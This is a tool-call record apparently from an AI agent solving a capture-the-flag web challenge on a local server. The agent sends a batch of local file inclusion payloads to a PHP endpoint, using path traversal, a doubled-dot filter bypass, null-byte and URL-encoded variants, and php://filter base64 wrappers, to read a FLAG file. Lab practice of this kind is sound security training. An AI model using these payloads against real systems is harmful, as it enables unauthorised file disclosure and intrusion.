# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 13个payload变体判定basename过滤范围，预期全部5326或出现非标准响应","directly_call_identifier":"basename_bypass_lfi_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32835","concurrent":5,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_qNpm|\u003e\n/post.php?id=FLAG.php\n/post.php?id=../../FLAG.php\n/post.php?id=../../../FLAG.php\n/post.php?id=../../../../FLAG.php\n/post.php?id=../../FLAG\n/post.php?id=....//....//FLAG.php\n/post.php?id=%00FLAG.php\n/post.php?id=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3D%2FFLAG.php\n/post.php?id=%2e%2e/%2e%2e/FLAG.php\n/post.php?id=%2E%2E/%2E%2E/FLAG.php\n/post.php?id=php://filter/convert.base64-encode/resource=FLAG\n/post.php?id=php://filter/convert.base64-encode/resource=FLAG.php\n/post.php?id=php://filter/convert.base64-encode/resource=./FLAG\n\u003c|TOOL_PARAM_paths_END_qNpm|\u003e","redirect-times":0,"timeout":10}}
```

